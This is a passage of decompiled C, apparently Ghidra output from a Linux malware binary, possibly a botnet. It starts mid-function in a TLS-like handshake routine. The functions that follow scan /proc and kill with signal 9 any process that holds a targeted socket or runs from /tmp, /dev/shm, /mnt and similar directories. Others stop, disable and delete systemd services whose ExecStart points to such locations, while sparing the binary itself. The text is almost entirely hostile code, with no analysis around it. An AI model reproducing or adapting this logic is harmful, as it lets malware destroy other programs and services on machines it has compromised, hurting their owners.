                        *(undefined1 **)(puVar31 + -0x1868) = puVar31 + -0x11f4;
                        *(undefined8 *)(puVar31 + -0x1870) = 0x10;
                        *(undefined1 **)(puVar31 + -0x1878) = puVar31 + -0x13f9;
                      }
                      else {
                        *(undefined1 **)(puVar31 + -0x1860) = puVar31 + -0x1780;
                        uVar32 = 0x10;
                        *(undefined1 **)(puVar31 + -0x1868) = puVar31 + -0x11f4;
                        *(undefined8 *)(puVar31 + -0x1870) = 0x10;
                        *(undefined1 **)(puVar31 + -0x1878) = puVar31 + -0x13f9;
                      }
                      *(undefined8 *)(puVar31 + -0x1880) = 0x40f193;
                      FUN_0040bac0(puVar31 + -0x1399,uVar32,puVar31 + -0x1439,0,puVar31 + -0x1419,
                                   0xd);
                      lVar28 = *(long *)(puVar31 + -0x1780);
                      *(undefined4 *)(puVar31 + -0x11b4) = 0x30316;
                      puVar31[-0x11b0] = (char)lVar28 + '\b';
                      *(undefined8 *)(puVar31 + -0x1860) = 0x40f1c9;
                      lVar24 = FUN_0045a1c0(iVar15,puVar31 + -0x11b4,5);
                      if (lVar24 == 5) {
                        lVar24 = lVar28 + 8;
                        *(undefined8 *)(puVar31 + -0x11af) = 0;
                        *(undefined8 *)(puVar31 + -0x1860) = 0x40f1fe;
                        FUN_0045c2a0(puVar31 + -0x11a7,puVar31 + -0x11f4,lVar28,0x33);
                        puVar30 = puVar31 + -0x11af;
LAB_0040f2de:
                        *(undefined8 *)(puVar31 + -0x1860) = 0x40f2e6;
                        lVar28 = FUN_0045a1c0(iVar15,puVar30,lVar24);
                        if (lVar28 != lVar24) goto LAB_0040f392;
                        iVar18 = 0;
                        *(undefined1 **)(puVar31 + -0x17a0) = puVar31 + -0x1788;
                        do {
                          while( true ) {
                            uVar32 = 0x2000;
                            puVar30 = puVar31 + 0xff0;
                            *(undefined8 *)(puVar31 + -0x1860) = 0x40f36b;
                            iVar19 = FUN_0040b438(iVar15,puVar31 + -0x178d,puVar30,
                                                  *(undefined8 *)(puVar31 + -0x17a0));
                            if ((iVar19 == -1) || (cVar12 = puVar31[-0x178d], cVar12 == '\x15'))
                            goto LAB_0040f392;
                            if (cVar12 != '\x14') break;
                            iVar18 = *(int *)(puVar31 + -0x17b0);
                          }
                        } while ((cVar12 != '\x16') || (iVar18 == 0));
                        uVar29 = *(ulong *)(puVar31 + -0x1788);
                        if (*(int *)(puVar31 + -0x17b4) == 0) {
                          if (0xf < uVar29) {
                            *(undefined4 *)(puVar31 + -0x1525) = uVar45;
                            *(undefined8 *)(puVar31 + -0x11af) = 0;
                            *(undefined8 *)(puVar31 + -0x1234) = *(undefined8 *)(puVar31 + -0x1525);
                            *(undefined2 *)(puVar31 + -0x11b4) = 0x316;
                            *(undefined4 *)(puVar31 + -0x122c) = *(undefined4 *)(puVar31 + -0x151d);
                            iVar18 = (int)uVar29 + -0x10;
                            puVar31[-0x11b2] = 3;
                            *(ushort *)(puVar31 + -0x11b1) =
                                 CONCAT11((char)iVar18,(char)((uint)iVar18 >> 8));
                            *(undefined8 *)(puVar31 + -0x1860) = uVar32;
                            *(ulong *)(puVar31 + -0x1868) = uVar29;
                            *(undefined8 *)(puVar31 + -0x1870) = 0x40f4dd;
                            iVar18 = FUN_0040b4fd(puVar31 + -0x1379,puVar31 + -0x1234,0,
                                                  puVar31 + -0x11b4,0xd,puVar30);
                            if (iVar18 == 0x10) {
                              cVar12 = puVar31[0xff0];
                              goto LAB_0040f4f1;
                            }
                          }
                        }
                        else if (0x17 < uVar29) {
                          iVar18 = (int)uVar29 + -0x18;
                          *(undefined4 *)(puVar31 + -0x1234) = uVar45;
                          *(ushort *)(puVar31 + -0x11b1) =
                               CONCAT11((char)iVar18,(char)((uint)iVar18 >> 8));
                          *(undefined8 *)(puVar31 + -0x1230) = *(undefined8 *)(puVar31 + 0xff0);
                          *(undefined2 *)(puVar31 + -0x11b4) = 0x316;
                          puVar31[-0x11b2] = 3;
                          *(undefined8 *)(puVar31 + -0x11af) = *(undefined8 *)(puVar31 + 0xff0);
                          if (*(int *)(puVar31 + -0x17b8) == 0x20) {
                            *(ulong *)(puVar31 + -0x1860) = uVar29 - 8;
                            uVar32 = 0x20;
                            *(undefined1 **)(puVar31 + -0x1868) = puVar31 + 0xff8;
                          }
                          else {
                            *(ulong *)(puVar31 + -0x1860) = uVar29 - 8;
                            uVar32 = 0x10;
                            *(undefined1 **)(puVar31 + -0x1868) = puVar31 + 0xff8;
                          }
                          *(undefined8 *)(puVar31 + -0x1870) = 0x40f439;
                          iVar18 = FUN_0040b6e3(puVar31 + -0x1379,uVar32,puVar31 + -0x1234,0,
                                                puVar31 + -0x11b4,0xd);
                          if (iVar18 == 0x10) {
                            cVar12 = puVar31[0xff8];
                            puVar30 = puVar31 + 0xff8;
LAB_0040f4f1:
                            if ((cVar12 == '\x14') && (puVar30[3] == '\f')) {
                              if (iVar17 == 0) {
                                *(undefined4 *)(puVar31 + -0x1748) = uVar16;
                                *(undefined4 *)(puVar31 + -0x1744) =
                                     *(undefined4 *)(puVar31 + -0x1848);
                                *(undefined4 *)(puVar31 + -0x1740) =
                                     *(undefined4 *)(puVar31 + -0x1858);
                                *(undefined4 *)(puVar31 + -0x173c) =
                                     *(undefined4 *)(puVar31 + -0x17d0);
                                *(undefined4 *)(puVar31 + -0x1738) =
                                     *(undefined4 *)(puVar31 + -0x1820);
                                *(undefined4 *)(puVar31 + -0x1734) =
                                     *(undefined4 *)(puVar31 + -0x1840);
                                *(undefined4 *)(puVar31 + -0x1730) =
                                     *(undefined4 *)(puVar31 + -0x1828);
                                *(undefined4 *)(puVar31 + -0x172c) =
                                     *(undefined4 *)(puVar31 + -0x1830);
                                *(undefined8 *)(puVar31 + -0x16e8) =
                                     *(undefined8 *)(puVar31 + -0x1838);
                                *(undefined4 *)(puVar31 + -0x16e0) =
                                     *(undefined4 *)(puVar31 + -0x1850);
                                puVar33 = (undefined4 *)(puVar31 + -0x1748);
                                puVar34 = (undefined4 *)(puVar31 + -0x1608);
                                for (lVar24 = 0x1c; lVar24 != 0; lVar24 = lVar24 + -1) {
                                  *puVar34 = *puVar33;
                                  puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                                  puVar34 = puVar34 + (ulong)bVar46 * -2 + 1;
                                }
                                *(undefined8 *)(puVar31 + -0x1860) = 0x40f663;
                                FUN_0040a82a(puVar31 + -0x1608,puVar31 + -0x1174);
                                uVar32 = 0x20;
                              }
                              else {
                                *(undefined8 *)(puVar31 + -0x16d8) =
                                     *(undefined8 *)(puVar31 + -0x1800);
                                *(undefined8 *)(puVar31 + -0x16d0) =
                                     *(undefined8 *)(puVar31 + -0x1808);
                                *(undefined8 *)(puVar31 + -0x16c8) =
                                     *(undefined8 *)(puVar31 + -0x1810);
                                *(undefined8 *)(puVar31 + -0x16c0) =
                                     *(undefined8 *)(puVar31 + -0x1818);
                                *(undefined8 *)(puVar31 + -0x16b8) =
                                     *(undefined8 *)(puVar31 + -0x17f8);
                                *(undefined8 *)(puVar31 + -0x16b0) =
                                     *(undefined8 *)(puVar31 + -0x17f0);
                                *(undefined8 *)(puVar31 + -0x16a8) =
                                     *(undefined8 *)(puVar31 + -0x17e8);
                                *(undefined8 *)(puVar31 + -0x16a0) =
                                     *(undefined8 *)(puVar31 + -0x17e0);
                                *(undefined8 *)(puVar31 + -0x1618) =
                                     *(undefined8 *)(puVar31 + -0x17d8);
                                *(undefined4 *)(puVar31 + -0x1610) =
                                     *(undefined4 *)(puVar31 + -0x17cc);
                                puVar33 = (undefined4 *)(puVar31 + -0x16d8);
                                puVar34 = (undefined4 *)(puVar31 + -0x1608);
                                for (lVar24 = 0x34; lVar24 != 0; lVar24 = lVar24 + -1) {
                                  *puVar34 = *puVar33;
                                  puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                                  puVar34 = puVar34 + (ulong)bVar46 * -2 + 1;
                                }
                                *(undefined8 *)(puVar31 + -0x1860) = 0x40f5bd;
                                FUN_0040abb5(puVar31 + -0x1608,puVar31 + -0x1174);
                                uVar32 = 0x30;
                              }
                              *(undefined8 *)(puVar31 + -0x1860) = 0xc;
                              lVar24 = 0;
                              *(undefined1 **)(puVar31 + -0x1868) = puVar31 + -0x11f4;
                              *(undefined8 *)(puVar31 + -0x1870) = 0x40f69a;
                              FUN_0040c559(iVar17,puVar31 + -0x12d4,0x30,"server finished",
                                           puVar31 + -0x1174,uVar32);
                              bVar23 = 0;
                              uVar32 = *(undefined8 *)(puVar31 + -0x1860);
                              do {
                                bVar26 = puVar30[lVar24 + 4] ^ (puVar31 + -0x11f4)[lVar24];
                                lVar24 = lVar24 + 1;
                                bVar23 = bVar23 | bVar26;
                              } while (lVar24 != 0xc);
                              if (bVar23 == 0) {
                                *(undefined8 *)(puVar31 + -0x1860) = 0x40f6c4;
                                piVar22 = (int *)FUN_0043c4b0(0x5098,uVar32,bVar26,
                                                              *(undefined8 *)(puVar31 + -0x1868));
                                if (piVar22 != (int *)0x0) {
                                  *piVar22 = iVar15;
                                  uVar16 = *(undefined4 *)(puVar31 + -0x17c8);
                                  *(undefined2 *)((long)piVar22 + 6) = 0x303;
                                  uVar32 = *(undefined8 *)(puVar31 + -0x17c0);
                                  *(short *)(piVar22 + 1) = (short)uVar16;
                                  *(undefined1 *)(piVar22 + 0x1c) = puVar31[-0x178f];
                                  piVar22[0x1d] = *(int *)(puVar31 + -0x17a8);
                                  *(undefined8 *)(puVar31 + -0x1860) = 0x40f716;
                                  FUN_0045c2a0(piVar22 + 2,puVar31 + -0x1399,uVar32,0x5090);
                                  *(undefined8 *)(puVar31 + -0x1860) = 0x40f734;
                                  FUN_0045c2a0(piVar22 + 0xd,puVar31 + -0x1379,
                                               *(undefined8 *)(puVar31 + -0x17c0),0x5064);
                                  *(undefined4 *)(puVar31 + -0x1525) = uVar45;
                                  lVar24 = 0xc;
                                  if (*(int *)(puVar31 + -0x17b4) != 0) {
                                    lVar24 = 4;
                                  }
                                  *(undefined4 *)(puVar31 + -0x1531) =
                                       *(undefined4 *)(puVar31 + -0x17ac);
                                  puVar30 = puVar31 + -0x1531;
                                  piVar40 = piVar22 + 10;
                                  for (lVar28 = lVar24; lVar28 != 0; lVar28 = lVar28 + -1) {
                                    *(undefined1 *)piVar40 = *puVar30;
                                    puVar30 = puVar30 + (ulong)bVar46 * -2 + 1;
                                    piVar40 = (int *)((long)piVar40 + (ulong)bVar46 * -2 + 1);
                                  }
                                  puVar30 = puVar31 + -0x1525;
                                  piVar40 = piVar22 + 0x15;
                                  for (; lVar24 != 0; lVar24 = lVar24 + -1) {
                                    *(undefined1 *)piVar40 = *puVar30;
                                    puVar30 = puVar30 + (ulong)bVar46 * -2 + 1;
                                    piVar40 = (int *)((long)piVar40 + (ulong)bVar46 * -2 + 1);
                                  }
                                  piVar22[0x18] = 1;
                                  piVar22[0x19] = 0;
                                  piVar22[0x1a] = 1;
                                  piVar22[0x1b] = 0;
LAB_0040f78b:
                                  *(undefined2 *)(piVar22 + 0x1f) = 1;
                                  piVar22[0x1e] = 0;
                                  piVar22[0x20] = 0;
                                  piVar22[0x21] = 0;
                                  piVar22[0x422] = 0;
                                  piVar22[0x423] = 0;
                                  piVar22[0x1424] = 0;
                                  piVar22[0x1425] = 0;
                                  goto LAB_0040fb3a;
                                }
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
LAB_0040f392:
    *(undefined8 *)(puVar31 + -0x1860) = 0x40f39a;
    FUN_00459d80(iVar15);
  }
  piVar22 = (int *)0x0;
LAB_0040fb3a:
  if (*(long *)(puVar31 + 0x12ff0) != *(long *)(in_FS_OFFSET + 0x28)) {
    *(undefined8 *)(puVar31 + -0x1860) = 0x40fb52;
    FUN_0045c240();
  }
  return piVar22;
LAB_0040e259:
  lVar28 = uVar20 + uVar41;
  goto LAB_0040e155;
}

// ---- FUN_0040fc22 @ 0040fc22 ----

undefined4 FUN_0040fc22(undefined4 *param_1)

{
  undefined4 uVar1;
  
  uVar1 = 0xffffffff;
  if (param_1 != (undefined4 *)0x0) {
    uVar1 = *param_1;
  }
  return uVar1;
}

// ---- FUN_0040ff64 @ 0040ff64 ----

undefined1  [16]
FUN_0040ff64(undefined8 param_1,ulong param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  
  iVar1 = FUN_004043e7(param_1,param_2,"/usr/lib/");
  if (iVar1 == -1) {
    iVar1 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/lib/systemd");
    if (iVar1 == -1) {
      iVar1 = FUN_004043e7(param_1,param_2 & 0xffffffff,&DAT_00513bf9);
      if (iVar1 == -1) {
        iVar1 = FUN_004043e7(param_1,param_2 & 0xffffffff,&DAT_00513c04);
        if (iVar1 == -1) {
          iVar1 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/usr/local/");
          if (iVar1 == -1) {
            iVar1 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/sbin/");
            if (iVar1 == -1) {
              iVar1 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/bin/");
              uVar2 = (ulong)(iVar1 != -1);
              goto LAB_00410008;
            }
          }
        }
      }
    }
  }
  uVar2 = 1;
LAB_00410008:
  auVar3._8_8_ = param_4;
  auVar3._0_8_ = uVar2;
  return auVar3;
}

// ---- FUN_00410046 @ 00410046 ----

undefined1  [16] FUN_00410046(undefined8 param_1,ulong param_2,ulong param_3,undefined8 param_4)

{
  undefined1 auVar1 [16];
  int iVar2;
  ulong uVar3;
  undefined1 auVar4 [16];
  
  if ((int)param_2 < 1) {
    auVar1._8_8_ = 0;
    auVar1._0_8_ = param_3;
    return auVar1 << 0x40;
  }
  iVar2 = FUN_004043e7(param_1,param_2,"/tmp/");
  if (iVar2 == -1) {
    iVar2 = FUN_004043e7(param_1,param_2 & 0xffffffff,&DAT_00513c1a);
    if (iVar2 == -1) {
      iVar2 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/dev/shm/");
      if (iVar2 == -1) {
        iVar2 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/var/run/");
        if (iVar2 == -1) {
          iVar2 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/data/local/tmp");
          if (iVar2 == -1) {
            iVar2 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/mnt/");
            if (iVar2 == -1) {
              iVar2 = FUN_004043e7(param_1,param_2 & 0xffffffff,&DAT_00513c4e);
              uVar3 = (ulong)(iVar2 != -1);
              goto LAB_004100f4;
            }
          }
        }
      }
    }
  }
  uVar3 = 1;
LAB_004100f4:
  auVar4._8_8_ = param_4;
  auVar4._0_8_ = uVar3;
  return auVar4;
}

// ---- FUN_004100f9 @ 004100f9 ----

undefined1  [16] FUN_004100f9(undefined8 param_1,ulong param_2,ulong param_3,undefined8 param_4)

{
  undefined1 auVar1 [16];
  int iVar2;
  int iVar3;
  ulong uVar4;
  undefined1 auVar5 [16];
  
  iVar3 = (int)param_2;
  if (iVar3 < 7) {
    auVar1._8_8_ = 0;
    auVar1._0_8_ = param_3;
    return auVar1 << 0x40;
  }
  iVar2 = FUN_004043e7(param_1,param_2,&DAT_00513c51);
  if (iVar2 == -1) {
    if (iVar3 < 9) {
      if (iVar3 != 8) {
        uVar4 = 0;
        goto LAB_00410156;
      }
    }
    else {
      iVar3 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/dev/shm/");
      if (iVar3 != -1) goto LAB_00410116;
    }
    iVar3 = FUN_004043e7(param_1,param_2 & 0xffffffff,"/dev/fd/");
    uVar4 = (ulong)(iVar3 != -1);
  }
  else {
LAB_00410116:
    uVar4 = 1;
  }
LAB_00410156:
  auVar5._8_8_ = param_4;
  auVar5._0_8_ = uVar4;
  return auVar5;
}

// ---- FUN_0041032e @ 0041032e ----

undefined8 FUN_0041032e(undefined8 param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  undefined8 uVar4;
  undefined1 *puVar5;
  char *pcVar6;
  long in_FS_OFFSET;
  char local_1220 [512];
  undefined1 local_1020 [4096];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  iVar2 = FUN_004041e1(local_1020,"/proc/");
  puVar5 = local_1020 + iVar2;
  iVar2 = FUN_004041e1(puVar5,param_1);
  FUN_004041e1(puVar5 + iVar2,"/status");
  iVar2 = FUN_00459f30(local_1020,0);
  if (-1 < iVar2) {
    pcVar6 = local_1220;
    iVar3 = FUN_00459ff0(iVar2,pcVar6,0x1ff);
    FUN_00459d80(iVar2);
    if (0 < iVar3) {
      local_1220[iVar3] = '\0';
      for (; *pcVar6 != '\0'; pcVar6 = pcVar6 + (cVar1 != '\0')) {
        iVar2 = FUN_0040416f(pcVar6,"PPid:",5);
        if (iVar2 != 0) {
          for (pcVar6 = pcVar6 + 5; (*pcVar6 == ' ' || (*pcVar6 == '\t')); pcVar6 = pcVar6 + 1) {
          }
          uVar4 = FUN_004205e0();
          goto LAB_00410421;
        }
        while( true ) {
          cVar1 = *pcVar6;
          if ((cVar1 == '\0') || (cVar1 == '\n')) break;
          pcVar6 = pcVar6 + 1;
        }
      }
    }
  }
  uVar4 = 0;
LAB_00410421:
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return uVar4;
}

// ---- FUN_00410445 @ 00410445 ----

void FUN_00410445(int param_1)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  
  lVar3 = FUN_00456a30("/proc");
  if (lVar3 != 0) {
    while( true ) {
      lVar4 = FUN_00456c30(lVar3);
      if (lVar4 == 0) break;
      if ((byte)(*(char *)(lVar4 + 0x13) - 0x30U) < 10) {
        iVar1 = FUN_0041032e(lVar4 + 0x13);
        if (iVar1 == param_1) {
          iVar1 = FUN_004205e0(lVar4 + 0x13);
          if (1 < iVar1) {
            iVar2 = FUN_00457fa0();
            if (iVar2 != iVar1) {
              iVar2 = FUN_00457fb0();
              if (iVar2 != iVar1) {
                FUN_004204e0(iVar1,9);
              }
            }
          }
        }
      }
    }
    FUN_004568d0(lVar3);
    return;
  }
  return;
}

// ---- FUN_004106b0 @ 004106b0 ----

void FUN_004106b0(undefined8 param_1,undefined4 param_2)

{
  undefined1 *puVar1;
  undefined8 uVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  long lVar7;
  long lVar8;
  long lVar9;
  undefined1 *puVar10;
  long in_FS_OFFSET;
  undefined1 local_5030 [20480];
  
  puVar1 = &stack0xffffffffffffffd0;
  do {
    puVar10 = puVar1;
    *(undefined8 *)(puVar10 + -0x1000) = *(undefined8 *)(puVar10 + -0x1000);
    puVar1 = puVar10 + -0x1000;
  } while (puVar10 + -0x1000 != local_5030);
  *(undefined4 *)(puVar10 + -0x1068) = param_2;
  *(undefined8 *)(puVar10 + 0x3ff0) = *(undefined8 *)(in_FS_OFFSET + 0x28);
  *(undefined8 *)(puVar10 + -0x1070) = 0x4106f5;
  uVar3 = FUN_00457fb0();
  *(undefined4 *)(puVar10 + -0x1064) = uVar3;
  *(undefined8 *)(puVar10 + -0x1070) = 0x41070a;
  iVar4 = FUN_004041e1(puVar10 + -0x1050,"socket:[");
  *(undefined8 *)(puVar10 + -0x1070) = 0x41071d;
  iVar5 = FUN_004041e1(puVar10 + (long)iVar4 + -0x1050,param_1);
  *(undefined2 *)(puVar10 + (long)iVar4 + -0x1050 + iVar5) = 0x5d;
  *(undefined8 *)(puVar10 + -0x1070) = 0x410731;
  lVar7 = FUN_00456a30("/proc");
  if (lVar7 != 0) {
LAB_0041073d:
    *(undefined8 *)(puVar10 + -0x1070) = 0x410745;
    lVar8 = FUN_00456c30(lVar7);
    if (lVar8 != 0) {
      if ((byte)(*(char *)(lVar8 + 0x13) - 0x31U) < 9) {
        lVar8 = lVar8 + 0x13;
        *(undefined8 *)(puVar10 + -0x1070) = 0x410765;
        iVar4 = FUN_004205e0(lVar8);
        if ((iVar4 != 1) && (iVar4 != *(int *)(puVar10 + -0x1068))) {
          *(undefined8 *)(puVar10 + -0x1070) = 0x41077a;
          iVar5 = FUN_0041032e(lVar8);
          if ((*(int *)(puVar10 + -0x1068) != iVar5) && (*(int *)(puVar10 + -0x1064) != iVar5)) {
            *(undefined8 *)(puVar10 + -0x1070) = 0x410799;
            iVar5 = FUN_004041e1(puVar10 + 0x1ff0,"/proc/");
            *(undefined8 *)(puVar10 + -0x1070) = 0x4107af;
            iVar6 = FUN_004041e1(puVar10 + (long)iVar5 + 0x1ff0,lVar8);
            puVar1 = puVar10 + 0x2ff0;
            *(undefined8 *)(puVar10 + -0x1070) = 0x4107ca;
            FUN_004041e1(puVar10 + (long)iVar5 + 0x1ff0 + iVar6,"/exe");
            *(undefined8 *)(puVar10 + -0x1070) = 0x4107df;
            iVar5 = FUN_0045a010(puVar10 + 0x1ff0,puVar1,0xfff);
            if (0 < iVar5) {
              puVar10[(long)iVar5 + 0x2ff0] = 0;
              *(undefined8 *)(puVar10 + -0x1070) = 0x41084a;
              iVar5 = FUN_004043e7(puVar1,iVar5,&DAT_00516722);
              if (iVar5 != -1) goto LAB_0041073d;
              if (0 < DAT_0055b884) {
                *(undefined8 *)(puVar10 + -0x1070) = 0x41086a;
                iVar5 = FUN_00404125(puVar1,&DAT_0055b8a0);
                if (iVar5 != 0) goto LAB_0041073d;
              }
            }
            puVar1 = puVar10 + -0x1010;
            *(undefined8 *)(puVar10 + -0x1070) = 0x4107f9;
            iVar5 = FUN_004041e1(puVar1,"/proc/");
            *(undefined8 *)(puVar10 + -0x1070) = 0x41080a;
            iVar6 = FUN_004041e1(puVar1 + iVar5,lVar8);
            *(undefined8 *)(puVar10 + -0x1070) = 0x41081c;
            FUN_004041e1(puVar1 + iVar5 + iVar6,"/fd");
            *(undefined8 *)(puVar10 + -0x1070) = 0x410824;
            lVar8 = FUN_00456a30(puVar1);
            if (lVar8 != 0) {
              do {
                do {
                  do {
                    *(undefined8 *)(puVar10 + -0x1070) = 0x410885;
                    lVar9 = FUN_00456c30(lVar8);
                    if (lVar9 == 0) goto LAB_00410919;
                  } while (*(char *)(lVar9 + 0x13) == '.');
                  *(long *)(puVar10 + -0x1060) = lVar9;
                  *(undefined8 *)(puVar10 + -0x1070) = 0x4108a4;
                  iVar5 = FUN_004041e1(puVar10 + -0x10,puVar1);
                  lVar9 = *(long *)(puVar10 + -0x1060);
                  puVar10[(long)iVar5 + -0x10] = 0x2f;
                  *(undefined8 *)(puVar10 + -0x1070) = 0x4108c5;
                  FUN_004041e1(puVar10 + (long)iVar5 + -0xf,lVar9 + 0x13);
                  *(undefined1 **)(puVar10 + -0x1060) = puVar10 + 0xff0;
                  *(undefined8 *)(puVar10 + -0x1070) = 0x4108e7;
                  iVar5 = FUN_0045a010(puVar10 + -0x10,puVar10 + 0xff0,0xfff);
                } while (iVar5 < 1);
                uVar2 = *(undefined8 *)(puVar10 + -0x1060);
                puVar10[(long)iVar5 + 0xff0] = 0;
                *(undefined8 *)(puVar10 + -0x1070) = 0x410904;
                iVar5 = FUN_00404125(uVar2,puVar10 + -0x1050);
              } while (iVar5 == 0);
              *(undefined8 *)(puVar10 + -0x1070) = 0x410919;
              FUN_004204e0(iVar4,9);
LAB_00410919:
              *(undefined8 *)(puVar10 + -0x1070) = 0x410921;
              FUN_004568d0(lVar8);
            }
          }
        }
      }
      goto LAB_0041073d;
    }
    *(undefined8 *)(puVar10 + -0x1070) = 0x41092e;
    FUN_004568d0(lVar7);
  }
  if (*(long *)(puVar10 + 0x3ff0) == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  *(undefined8 *)(puVar10 + -0x1070) = 0x410946;
  FUN_0045c240();
}

// ---- FUN_00410958 @ 00410958 ----

bool FUN_00410958(void)

{
  long lVar1;
  
  if (DAT_00557704 < 1) {
    lVar1 = FUN_0045a010("/proc/self/exe",&DAT_00557720,0xfff);
    if (0 < lVar1) {
      (&DAT_00557720)[lVar1] = 0;
      DAT_00557704 = (int)lVar1;
    }
    return 0 < lVar1;
  }
  return true;
}

// ---- FUN_00410ade @ 00410ade ----

void FUN_00410ade(void)

{
  int iVar1;
  undefined4 uVar2;
  long lVar3;
  long lVar4;
  long lVar5;
  long lVar6;
  undefined4 *puVar7;
  long in_FS_OFFSET;
  byte bVar8;
  undefined1 local_1630 [512];
  undefined4 local_1430 [128];
  undefined1 local_1230 [512];
  undefined1 local_1030 [4096];
  long local_30;
  
  bVar8 = 0;
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  lVar3 = FUN_00456a30("/etc/systemd/system");
  if (lVar3 == 0) {
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      return;
    }
  }
  else {
LAB_00410b20:
    lVar4 = FUN_00456c30(lVar3);
    if (lVar4 != 0) {
      if (*(char *)(lVar4 + 0x13) != '.') {
        lVar4 = lVar4 + 0x13;
        lVar5 = thunk_FUN_0043f7e0(lVar4,".service");
        if (lVar5 != 0) {
          FUN_0045c180(local_1630,0x200,2,0x200,"/etc/systemd/system/%s",lVar4);
          iVar1 = FUN_004105d6(local_1630,local_1030,0xfff);
          if (0 < iVar1) {
            local_1030[iVar1] = 0;
            lVar5 = thunk_FUN_0043f7e0(local_1030,"ExecStart");
            if (lVar5 != 0) {
              puVar7 = local_1430;
              for (lVar6 = 0x80; lVar6 != 0; lVar6 = lVar6 + -1) {
                *puVar7 = 0;
                puVar7 = puVar7 + (ulong)bVar8 * -2 + 1;
              }
              iVar1 = FUN_00421f80(lVar5,"ExecStart=%511s",local_1430);
              if (iVar1 == 1) {
                uVar2 = thunk_FUN_0043ec50(local_1430);
                iVar1 = FUN_0041000c(local_1430,uVar2);
                if (iVar1 == 0) {
                  uVar2 = thunk_FUN_0043ec50(local_1430);
                  iVar1 = FUN_00410046(local_1430,uVar2);
                  if (iVar1 == 0) {
                    uVar2 = thunk_FUN_0043ec50(local_1430);
                    iVar1 = FUN_004100f9(local_1430,uVar2);
                    if (iVar1 == 0) goto LAB_00410b20;
                  }
                }
                FUN_0045c180(local_1230,0x200,2,0x200,"systemctl stop %s",lVar4);
                FUN_00421920(local_1230);
                FUN_0045c180(local_1230,0x200,2,0x200,"systemctl disable %s",lVar4);
                FUN_00421920(local_1230);
                FUN_0041099d(local_1630);
                FUN_0045a110(local_1630);
              }
            }
          }
        }
      }
      goto LAB_00410b20;
    }
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      FUN_004568d0(lVar3);
      return;
    }
  }
  FUN_0045c240();
}

// ---- FUN_00410cfe @ 00410cfe ----

int FUN_00410cfe(undefined4 param_1,undefined1 *param_2,int param_3)

{
  int iVar1;
  int iVar2;
  long in_FS_OFFSET;
  undefined1 local_70 [64];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0045c180(local_70,0x40,2,0x40,"/proc/%d/comm",param_1);
  iVar1 = FUN_00459f30(local_70,0);
  if (-1 < iVar1) {
    iVar2 = FUN_00459ff0(iVar1,param_2,(long)(param_3 + -1));
    FUN_00459d80(iVar1);
    if (0 < iVar2) {
      if (param_2[(long)iVar2 + -1] == '\n') {
        iVar2 = iVar2 + -1;
      }
      param_2[iVar2] = 0;
      goto LAB_00410d96;
    }
    *param_2 = 0;
  }
  iVar2 = 0;
LAB_00410d96:
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar2;
}

// ---- FUN_00410db8 @ 00410db8 ----

int FUN_00410db8(undefined4 param_1,long param_2,int param_3)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long in_FS_OFFSET;
  undefined1 local_70 [64];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0045c180(local_70,0x40,2,0x40,"/proc/%d/cmdline",param_1);
  iVar1 = FUN_00459f30(local_70,0);
  if (-1 < iVar1) {
    iVar2 = FUN_00459ff0(iVar1,param_2,(long)(param_3 + -1));
    FUN_00459d80(iVar1);
    if (0 < iVar2) {
      lVar3 = 0;
      do {
        if (*(char *)(param_2 + lVar3) == '\0') {
          *(undefined1 *)(param_2 + lVar3) = 0x20;
        }
        lVar3 = lVar3 + 1;
      } while ((int)lVar3 < iVar2);
      *(undefined1 *)(param_2 + iVar2) = 0;
      goto LAB_00410e54;
    }
  }
  iVar2 = 0;
LAB_00410e54:
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar2;
}

// ---- FUN_00410e77 @ 00410e77 ----

void FUN_00410e77(void)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  long lVar5;
  undefined1 *puVar6;
  long in_FS_OFFSET;
  undefined1 local_2060 [4096];
  undefined1 local_1060 [4128];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  lVar4 = FUN_00456a30("/etc/systemd/system");
  if (lVar4 != 0) {
LAB_00410ec6:
    lVar5 = FUN_00456c30(lVar4);
    if (lVar5 != 0) {
      if (*(char *)(lVar5 + 0x13) != '.') {
        lVar5 = lVar5 + 0x13;
        uVar1 = FUN_00404111(lVar5);
        iVar2 = FUN_004043e7(lVar5,uVar1,"network-dispatch");
        if (iVar2 == -1) {
          uVar1 = FUN_00404111(lVar5);
          iVar2 = FUN_004043e7(lVar5,uVar1,&DAT_00516722);
          if (iVar2 == -1) {
            puVar6 = local_2060;
            FUN_0045c180(puVar6,0x1000,2,0x1000,"/etc/systemd/system/%s",lVar5);
            iVar2 = FUN_004101a0(lVar5);
            if (iVar2 == 0) {
              uVar1 = FUN_00404111(lVar5);
              iVar2 = FUN_004043e7(lVar5,uVar1,".service");
